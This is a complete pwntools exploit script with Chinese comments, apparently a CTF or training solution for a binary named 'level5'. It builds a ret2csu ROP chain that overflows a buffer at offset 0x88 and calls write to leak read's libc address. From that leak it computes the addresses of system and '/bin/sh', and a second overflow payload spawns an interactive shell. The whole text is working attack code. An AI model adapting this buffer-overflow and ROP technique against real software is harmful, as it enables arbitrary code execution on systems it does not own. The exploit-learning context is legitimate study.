from pwn import *

context.arch = 'amd64'
context.log_level = 'debug'

elf = ELF('./level5')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

csu_pop = 0x40061a
csu_call = 0x400600
write_got = elf.got['write']
read_got = 0x601020
main_addr = 0x400587

def csu(r12, r13, r14, r15, ret_addr):
    payload = p64(csu_pop)
    payload += p64(0)    # rbx = 0
    payload += p64(1)    # rbp = 1
    payload += p64(r12)  # 要调用的函数指针（GOT 表）
    payload += p64(r13)  # rdx (要打印的字节数)
    payload += p64(r14)  # rsi (要打印的地址)
    payload += p64(r15)  # rdi (文件描述符)
    payload += p64(csu_call)
    payload += p64(0) * 7 # 填坑
    payload += p64(ret_addr)
    return payload

# 偏移量 0x88
payload1 = b'A' * 0x88
# 执行 write(1, read_got, 8)
payload1 += csu(write_got, 8, read_got, 1, main_addr)

p = process('./level5')

# 程序一开头 main 函数里自带了一个 write，会打印 "Hello, World\n"
# 必须先把这句提示语接收掉，否则等下泄露的 8 字节地址里会混入这句提示语
p.recvuntil(b'Hello, World\n') 

p.send(payload1)

# 接收泄露的 8 字节地址
leaked_read = u64(p.recv(8))
log.success(f"Leaked read addr: {hex(leaked_read)}")

# 计算 system 和 /bin/sh
libc_base = leaked_read - libc.symbols['read']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))

log.success(f"System address: {hex(system_addr)}")
log.success(f"/bin/sh address: {hex(binsh_addr)}")

# 第二阶段：调用 system("/bin/sh")
pop_rdi = 0x400623
ret_gadget = 0x400586

# 第二次攻击 payload
payload2 = b'A' * 0x88
payload2 += p64(ret_gadget)
payload2 += p64(pop_rdi)
payload2 += p64(binsh_addr)
payload2 += p64(system_addr)

# 发送
p.send(payload2)
p.interactive()
